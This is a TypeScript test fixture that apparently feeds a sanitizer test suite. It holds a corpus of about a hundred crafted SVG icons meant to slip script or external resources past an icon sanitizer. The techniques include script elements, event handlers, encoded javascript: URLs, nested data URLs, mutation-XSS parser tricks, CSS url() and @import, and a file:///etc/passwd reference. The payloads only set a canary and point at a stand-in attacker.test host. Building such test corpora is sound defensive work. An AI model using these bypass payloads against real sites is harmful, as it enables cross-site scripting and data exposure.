/**
 * Icon markup that tries to get script or an external resource past the icon
 * sanitizer (ADR ICO-2). Every payload is well-formed XML unless its attack
 * says otherwise, and most carry plain artwork beside the attack, so that
 * the sanitizer cannot pass by throwing the whole icon away: it has to remove
 * the attack and keep the rest.
 *
 * The payload code only sets a canary (`window.__egonExecuted`). Hosts under
 * `attacker.test` cannot resolve.
 */

import { encodeUtf8Base64 } from "./unicodeIcons";

export interface BypassPayload {
    attack: string;
    svg: string;
}

const CANARY = "window.__egonExecuted=true";
const ARTWORK = '<path d="M2 2h20v20H2z"/>';
const OPEN =
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 24 24">';
const CLOSE = "</svg>";

function icon(body: string): string {
    return `${OPEN}${ARTWORK}${body}${CLOSE}`;
}

function svgDataUrl(svg: string): string {
    return `data:image/svg+xml;base64,${encodeUtf8Base64(svg)}`;
}

const SCRIPTED_ICON = icon(`<script>${CANARY}</script>`);
const LOADING_ICON = `<svg xmlns="http://www.w3.org/2000/svg" onload="${CANARY}">${ARTWORK}</svg>`;

/** An SVG data URL inside an SVG data URL, `levels` deep, scripted at the bottom. */
function nestedImages(levels: number): string {
    let svg = LOADING_ICON;
    for (let level = 0; level < levels; level++) {
        svg = icon(`<image width="4" height="4" href="${svgDataUrl(svg)}"/>`);
    }
    return svg;
}

export const SANITIZER_BYPASS_CORPUS: readonly BypassPayload[] = [
    // Script elements
    { attack: "a script element", svg: icon(`<script>${CANARY}</script>`) },
    {
        attack: "a script element with CDATA",
        svg: icon(`<script type="text/javascript"><![CDATA[${CANARY}]]></script>`),
    },
    {
        attack: "a script element with an external xlink:href",
        svg: icon('<script xlink:href="https://attacker.test/x.js"/>'),
    },
    {
        attack: "a module script",
        svg: icon(`<script type="module">${CANARY}</script>`),
    },
    {
        attack: "a script element with an svg: prefix",
        svg: icon(
            `<svg:script xmlns:svg="http://www.w3.org/2000/svg">${CANARY}</svg:script>`,
        ),
    },
    {
        attack: "an XHTML script element",
        svg: icon(
            `<html:script xmlns:html="http://www.w3.org/1999/xhtml">${CANARY}</html:script>`,
        ),
    },
    {
        attack: "a script element inside defs",
        svg: icon(`<defs><script>${CANARY}</script></defs>`),
    },
    {
        attack: "a script element nested deep in groups",
        svg: icon(`<g><g><g><g><g><script>${CANARY}</script></g></g></g></g></g>`),
    },
    {
        attack: "an uppercase SCRIPT element the HTML parser lowercases",
        svg: icon(`<SCRIPT>${CANARY}</SCRIPT>`),
    },
    {
        attack: "an SVG Tiny handler element",
        svg: icon(
            `<handler type="application/ecmascript" ev:event="load" xmlns:ev="http://www.w3.org/2001/xml-events">${CANARY}</handler>`,
        ),
    },
    {
        attack: "an XML Events listener element",
        svg: icon(
            '<ev:listener xmlns:ev="http://www.w3.org/2001/xml-events" event="load" handler="#h"/>',
        ),
    },

    // Event handlers
    { attack: "onload on the root", svg: LOADING_ICON },
    {
        attack: "onclick on artwork",
        svg: icon(`<rect width="4" height="4" onclick="${CANARY}"/>`),
    },
    {
        attack: "onmouseover on a group",
        svg: icon(`<g onmouseover="${CANARY}"><circle r="2"/></g>`),
    },
    {
        attack: "onerror on an image that cannot load",
        svg: icon(`<image href="#missing" width="4" height="4" onerror="${CANARY}"/>`),
    },
    {
        attack: "onfocusin with a tabindex",
        svg: icon(`<rect width="4" height="4" tabindex="0" onfocusin="${CANARY}"/>`),
    },
    {
        attack: "an uppercase ONLOAD the HTML parser lowercases",
        svg: `<svg xmlns="http://www.w3.org/2000/svg" ONLOAD="${CANARY}">${ARTWORK}</svg>`,
    },
    {
        attack: "a namespaced onload attribute",
        svg: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/2000/svg" x:onload="${CANARY}">${ARTWORK}</svg>`,
    },
    {
        attack: "an event handler written with character references",
        svg: icon(
            '<rect width="4" height="4" onclick="&#119;indow.__egonExecuted&#61;true"/>',
        ),
    },
    {
        attack: "onpointerenter on a use element",
        svg: icon(
            `<defs><circle id="dot" r="2"/></defs><use href="#dot" onpointerenter="${CANARY}"/>`,
        ),
    },
    {
        attack: "a CSS animation start handler",
        svg: icon(
            `<rect width="4" height="4" style="animation:spin 1s" onanimationstart="${CANARY}"/>`,
        ),
    },

    // javascript: and other script URLs
    {
        attack: "a javascript: href on a link",
        svg: icon(`<a href="javascript:${CANARY}"><circle r="2"/></a>`),
    },
    {
        attack: "a javascript: xlink:href on a link",
        svg: icon(`<a xlink:href="javascript:${CANARY}"><circle r="2"/></a>`),
    },
    {
        attack: "a javascript: href on an image",
        svg: icon(`<image width="4" height="4" href="javascript:${CANARY}"/>`),
    },
    {
        attack: "a javascript: href on a use element",
        svg: icon(`<use href="javascript:${CANARY}"/>`),
    },
    {
        attack: "a javascript: scheme broken by a tab",
        svg: icon(`<a href="java&#9;script:${CANARY}"><circle r="2"/></a>`),
    },
    {
        attack: "a javascript: scheme written with character references",
        svg: icon(
            '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;window.__egonExecuted=true"><circle r="2"/></a>',
        ),
    },
    {
        attack: "an uppercase JAVASCRIPT: scheme",
        svg: icon(`<a href="JAVASCRIPT:${CANARY}"><circle r="2"/></a>`),
    },
    {
        attack: "a javascript: scheme after leading whitespace and a control character",
        svg: icon(`<a href=" &#1;javascript:${CANARY}"><circle r="2"/></a>`),
    },
    {
        attack: "a vbscript: href",
        svg: icon('<a href="vbscript:msgbox(1)"><circle r="2"/></a>'),
    },
    {
        attack: "a javascript: href under another xlink prefix",
        svg: icon(
            `<a xmlns:l="http://www.w3.org/1999/xlink" l:href="javascript:${CANARY}"><circle r="2"/></a>`,
        ),
    },
    {
        attack: "an xlink prefix bound to the SVG namespace",
        svg: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/2000/svg">${ARTWORK}<a xlink:href="javascript:${CANARY}"><circle r="2"/></a></svg>`,
    },
    {
        attack: "a javascript: href on feImage",
        svg: icon(
            `<filter id="f"><feImage href="javascript:${CANARY}"/></filter><rect width="4" height="4" filter="url(#f)"/>`,
        ),
    },
    {
        attack: "a javascript: href on textPath",
        svg: icon(
            `<defs><path id="line" d="M0 0h24"/></defs><text><textPath href="javascript:${CANARY}">x</textPath></text>`,
        ),
    },
    {
        attack: "a data:text/html link",
        svg: icon(
            `<a href="data:text/html,&lt;script&gt;${CANARY}&lt;/script&gt;"><circle r="2"/></a>`,
        ),
    },
    {
        attack: "a base64 data:text/html link",
        svg: icon(
            `<a href="data:text/html;base64,${encodeUtf8Base64(`<script>${CANARY}</script>`)}"><circle r="2"/></a>`,
        ),
    },
    {
        attack: "a data:text/html image",
        svg: icon(
            `<image width="4" height="4" href="data:text/html;base64,${encodeUtf8Base64(`<script>${CANARY}</script>`)}"/>`,
        ),
    },
    {
        attack: "a scripted SVG in a percent-encoded image data URL",
        svg: icon(
            `<image width="4" height="4" href="data:image/svg+xml,${encodeURIComponent(SCRIPTED_ICON)}"/>`,
        ),
    },
    {
        attack: "a scripted SVG in a base64 image data URL",
        svg: icon(`<image width="4" height="4" href="${svgDataUrl(SCRIPTED_ICON)}"/>`),
    },
    {
        attack: "a scripted SVG in an image data URL with a charset",
        svg: icon(
            `<image width="4" height="4" href="data:image/svg+xml;charset=utf-8;base64,${encodeUtf8Base64(LOADING_ICON)}"/>`,
        ),
    },
    {
        attack: "SVG markup disguised as a PNG data URL",
        svg: icon(
            `<image width="4" height="4" href="data:image/png;base64,${encodeUtf8Base64(SCRIPTED_ICON)}"/>`,
        ),
    },
    {
        attack: "a raster data URL with an extra media-type parameter",
        svg: icon(
            '<image width="4" height="4" href="data:image/png;name=x.html;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII="/>',
        ),
    },
    {
        attack: "a scripted SVG five image data URLs deep",
        svg: nestedImages(5),
    },

    // External references
    {
        attack: "a use element pointing into another document",
        svg: icon('<use href="https://attacker.test/sprite.svg#icon"/>'),
    },
    {
        attack: "a use element with an external xlink:href",
        svg: icon('<use xlink:href="https://attacker.test/sprite.svg#icon"/>'),
    },
    {
        attack: "a use element with a protocol-relative URL",
        svg: icon('<use href="//attacker.test/sprite.svg#icon"/>'),
    },
    {
        attack: "a use element pointing into an SVG data URL",
        svg: icon(`<use href="${svgDataUrl(SCRIPTED_ICON)}#icon"/>`),
    },
    {
        attack: "an image loaded over the network",
        svg: icon('<image width="4" height="4" href="https://attacker.test/pixel.png"/>'),
    },
    {
        attack: "an image loaded from a file URL",
        svg: icon('<image width="4" height="4" href="file:///etc/passwd"/>'),
    },
    {
        attack: "a pattern inheriting from another document",
        svg: icon(
            '<pattern id="p" xlink:href="https://attacker.test/p.svg#p"/><rect width="4" height="4" fill="url(#p)"/>',
        ),
    },
    {
        attack: "an feImage loaded over the network",
        svg: icon(
            '<filter id="f"><feImage xlink:href="https://attacker.test/x.png"/></filter><rect width="4" height="4" filter="url(#f)"/>',
        ),
    },
    {
        attack: "a tref element pointing into another document",
        svg: icon('<text><tref xlink:href="https://attacker.test/t.svg#t"/></text>'),
    },
    {
        attack: "a font-face-uri pointing into another document",
        svg: icon(
            '<font-face font-family="x"><font-face-src><font-face-uri xlink:href="https://attacker.test/f.svg#f"/></font-face-src></font-face>',
        ),
    },
    {
        attack: "an xml:base that turns local references into script URLs",
        svg: `<svg xmlns="http://www.w3.org/2000/svg" xml:base="javascript:${CANARY}//">${ARTWORK}<a href="#x"><circle r="2"/></a></svg>`,
    },

    // foreignObject and HTML
    {
        attack: "a foreignObject with an iframe",
        svg: icon(
            '<foreignObject width="4" height="4"><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://attacker.test"/></foreignObject>',
        ),
    },
    {
        attack: "a foreignObject with an image error handler",
        svg: icon(
            `<foreignObject width="4" height="4"><img xmlns="http://www.w3.org/1999/xhtml" src="x" onerror="${CANARY}"/></foreignObject>`,
        ),
    },
    {
        attack: "a foreignObject inside switch",
        svg: icon(
            `<switch><foreignObject width="4" height="4"><body xmlns="http://www.w3.org/1999/xhtml" onload="${CANARY}"/></foreignObject><text>x</text></switch>`,
        ),
    },
    {
        attack: "a foreignObject with an svg: prefix",
        svg: icon(
            `<svg:foreignObject xmlns:svg="http://www.w3.org/2000/svg"><img xmlns="http://www.w3.org/1999/xhtml" src="x" onerror="${CANARY}"/></svg:foreignObject>`,
        ),
    },
    {
        attack: "a lowercase foreignobject the HTML parser corrects",
        svg: icon(
            `<foreignobject><img xmlns="http://www.w3.org/1999/xhtml" src="x" onerror="${CANARY}"/></foreignobject>`,
        ),
    },
    {
        attack: "an iframe element in the SVG namespace",
        svg: icon('<iframe src="https://attacker.test"/>'),
    },
    {
        attack: "embed and object elements",
        svg: icon(
            '<embed src="https://attacker.test/x.swf"/><object data="https://attacker.test/x.html"/>',
        ),
    },
    {
        attack: "an HTML image under a switched default namespace",
        svg: icon(
            `<g><img xmlns="http://www.w3.org/1999/xhtml" src="x" onerror="${CANARY}"/></g>`,
        ),
    },
    {
        attack: "MathML with an HTML image inside",
        svg: icon(
            `<math xmlns="http://www.w3.org/1998/Math/MathML"><mtext><img xmlns="http://www.w3.org/1999/xhtml" src="x" onerror="${CANARY}"/></mtext></math>`,
        ),
    },
    {
        attack: "an svg root in the XHTML namespace",
        svg: `<svg xmlns="http://www.w3.org/1999/xhtml"><script>${CANARY}</script>${ARTWORK}</svg>`,
    },

    // CDATA, entities, comments and processing instructions
    {
        attack: "CDATA that spells a script element inside text",
        svg: icon(`<text><![CDATA[<script>${CANARY}</script>]]></text>`),
    },
    {
        attack: "CDATA that closes title and opens an HTML image",
        svg: icon(
            `<title><![CDATA[</title><img src="x" onerror="${CANARY}">]]></title>`,
        ),
    },
    {
        attack: "an internal entity that expands to a script element",
        svg: `<!DOCTYPE svg [<!ENTITY x "<script>${CANARY}</script>">]>${icon("<g>&x;</g>")}`,
    },
    {
        attack: "character references that spell a script element inside text",
        svg: icon(`<text>&#60;script&#62;${CANARY}&#60;/script&#62;</text>`),
    },
    {
        attack: "a comment the HTML parser closes early",
        svg: icon(`<!--><img src="x" onerror="${CANARY}">-->`),
    },
    {
        attack: "a three-dash comment the HTML parser closes early",
        svg: icon(`<!---><img src="x" onerror="${CANARY}">-->`),
    },
    {
        attack: "a processing instruction the HTML parser ends at its first >",
        svg: icon(`<?x ><img src="x" onerror="${CANARY}">?>`),
    },
    {
        attack: "an xml-stylesheet processing instruction",
        svg: `<?xml-stylesheet type="text/xsl" href="https://attacker.test/x.xsl"?>${icon("")}`,
    },
    {
        attack: "an uppercase xml-stylesheet processing instruction",
        svg: `<?XML-STYLESHEET href="https://attacker.test/x.css"?>${icon("")}`,
    },

    // Mutation XSS: markup the HTML parser reads differently from the XML parser
    {
        attack: "a desc whose CDATA closes it and opens an HTML image",
        svg: icon(
            `<desc><![CDATA[</desc><img src="x" onerror="${CANARY}">]]></desc>`,
        ),
    },
    {
        attack: "an attribute value that closes title and opens an HTML image",
        svg: icon(
            `<title data-x="&lt;/title&gt;&lt;img src=x onerror=${CANARY}&gt;">t</title>`,
        ),
    },
    {
        attack: "escaped text that closes text and opens an HTML image",
        svg: icon(`<text>&lt;/text&gt;&lt;img src=x onerror=${CANARY}&gt;</text>`),
    },
    {
        attack: "an HTML paragraph whose style hides an image in an attribute",
        svg: icon(
            `<p xmlns="http://www.w3.org/1999/xhtml"><style><a id="&lt;/style&gt;&lt;img src=1 onerror=${CANARY}&gt;"/></style></p>`,
        ),
    },
    {
        attack: "an SVG-namespace p that breaks the HTML parser out of svg",
        svg: icon(
            `<p/><style>&lt;img src=x onerror=${CANARY}&gt;</style>`,
        ),
    },
    {
        attack: "MathML mglyph and style nesting",
        svg: icon(
            `<math xmlns="http://www.w3.org/1998/Math/MathML"><mtext><table xmlns="http://www.w3.org/1999/xhtml"><mglyph xmlns="http://www.w3.org/1998/Math/MathML"><style xmlns="http://www.w3.org/1999/xhtml">&lt;img src=x onerror=${CANARY}&gt;</style></mglyph></table></mtext></math>`,
        ),
    },
    {
        attack: "an SVG-namespace font with color that breaks out of svg",
        svg: icon(
            `<font color="red"/><title>&lt;/title&gt;&lt;img src=x onerror=${CANARY}&gt;</title>`,
        ),
    },
    {
        attack: "SVG-namespace raw-text element names",
        svg: icon(
            `<xmp>&lt;/xmp&gt;&lt;img src=x onerror=${CANARY}&gt;</xmp><noscript>&lt;/noscript&gt;&lt;img src=x onerror=${CANARY}&gt;</noscript>`,
        ),
    },
    {
        attack: "a template element",
        svg: icon(`<template><script>${CANARY}</script></template>`),
    },

    // CSS
    { attack: "a style element", svg: icon("<style>path{fill:red}</style>") },
    {
        attack: "a style element with @import",
        svg: icon("<style>@import url(https://attacker.test/x.css);</style>"),
    },
    {
        attack: "an external fill url() in style",
        svg: icon('<rect width="4" height="4" style="fill:url(https://attacker.test/p.svg#p)"/>'),
    },
    {
        attack: "an external filter url() in style",
        svg: icon('<rect width="4" height="4" style="filter:url(\'https://attacker.test/f.svg#f\')"/>'),
    },
    {
        attack: "a background-image url() in style",
        svg: icon('<rect width="4" height="4" style="background-image:url(https://attacker.test/x.png)"/>'),
    },
    {
        attack: "a CSS escape that spells url() in style",
        svg: icon('<rect width="4" height="4" style="fill:\\75 rl(https://attacker.test/p.svg#p)"/>'),
    },
    {
        attack: "@import inside a style attribute",
        svg: icon('<rect width="4" height="4" style="@import url(https://attacker.test/x.css);fill:red"/>'),
    },
    {
        attack: "an IE expression() in style",
        svg: icon(`<rect width="4" height="4" style="width:expression(${CANARY})"/>`),
    },
    {
        attack: "a -moz-binding in style",
        svg: icon('<rect width="4" height="4" style="-moz-binding:url(https://attacker.test/x.xml#x)"/>'),
    },
    {
        attack: "an IE behavior in style",
        svg: icon('<rect width="4" height="4" style="behavior:url(https://attacker.test/x.htc)"/>'),
    },
    {
        attack: "a custom property that carries an external url()",
        svg: icon('<rect width="4" height="4" style="--x:url(https://attacker.test/p.svg#p);fill:var(--x)"/>'),
    },
    {
        attack: "an external url() in a fill attribute",
        svg: icon('<rect width="4" height="4" fill="url(https://attacker.test/p.svg#p)"/>'),
    },
    {
        attack: "an external url() in a filter attribute",
        svg: icon('<rect width="4" height="4" filter="url(https://attacker.test/f.svg#f)"/>'),
    },
    {
        attack: "a CSS escape that spells url() in a filter attribute",
        svg: icon('<rect width="4" height="4" filter="\\75 rl(https://attacker.test/f.svg#f)"/>'),
    },
    {
        attack: "a CSS escape that spells url() in a mask attribute",
        svg: icon('<rect width="4" height="4" mask="\\75 rl(https://attacker.test/m.svg#m)"/>'),
    },
    {
        attack: "an image-set() without url() in a mask attribute",
        svg: icon('<rect width="4" height="4" mask="image-set(\'https://attacker.test/m.png\' 1x)"/>'),
    },
    {
        attack: "a -webkit-image-set() without url() in a mask attribute",
        svg: icon('<rect width="4" height="4" mask="-webkit-image-set(\'https://attacker.test/w.png\' 1x)"/>'),
    },
    {
        attack: "an uppercase IMAGE-SET() with a scheme-relative URL on a group",
        svg: icon('<g mask="IMAGE-SET(\'//attacker.test/g.png\' 1x)"><rect width="4" height="4"/></g>'),
    },
    {
        attack: "an image-set() without url() in a mask style",
        svg: icon('<rect width="4" height="4" style="mask:image-set(\'https://attacker.test/s.png\' 1x)"/>'),
    },
    {
        attack: "a quoted external url() in a clip-path attribute",
        svg: icon('<rect width="4" height="4" clip-path="url( \'https://attacker.test/c.svg#c\' )"/>'),
    },
    {
        attack: "an external url() in a cursor attribute",
        svg: icon('<rect width="4" height="4" cursor="url(https://attacker.test/c.png), auto"/>'),
    },
    {
        attack: "a CSS escape that spells url() in a cursor attribute",
        svg: icon('<rect width="4" height="4" cursor="\\75 rl(https://attacker.test/c.png), auto"/>'),
    },
    {
        attack: "an SVG data URL as a marker",
        svg: icon(
            `<path d="M0 0h4" marker-start="url(${svgDataUrl(SCRIPTED_ICON)}#m)"/>`,
        ),
    },

    // Animation onto href and handlers
    {
        attack: "animate that writes a javascript: href",
        svg: icon(
            `<a href="#x"><animate attributeName="href" values="javascript:${CANARY}"/><circle r="2"/></a>`,
        ),
    },
    {
        attack: "set that writes a javascript: href",
        svg: icon(
            `<a><set attributeName="href" to="javascript:${CANARY}"/><circle r="2"/></a>`,
        ),
    },
    {
        attack: "animate that writes a javascript: xlink:href",
        svg: icon(
            `<a xlink:href="#x"><animate attributeName="xlink:href" from="#x" to="javascript:${CANARY}" dur="1s"/><circle r="2"/></a>`,
        ),
    },
    {
        attack: "animateTransform with onbegin",
        svg: icon(
            `<rect width="4" height="4"><animateTransform attributeName="transform" type="rotate" dur="1s" onbegin="${CANARY}"/></rect>`,
        ),
    },
    {
        attack: "animateMotion following an external path",
        svg: icon(
            '<rect width="4" height="4"><animateMotion dur="1s"><mpath xlink:href="https://attacker.test/p.svg#p"/></animateMotion></rect>',
        ),
    },
    {
        attack: "discard with onbegin",
        svg: icon(`<discard begin="0s" onbegin="${CANARY}"/>`),
    },
    {
        attack: "set that writes an onclick handler",
        svg: icon(
            `<rect width="4" height="4"><set attributeName="onclick" to="${CANARY}"/></rect>`,
        ),
    },
];
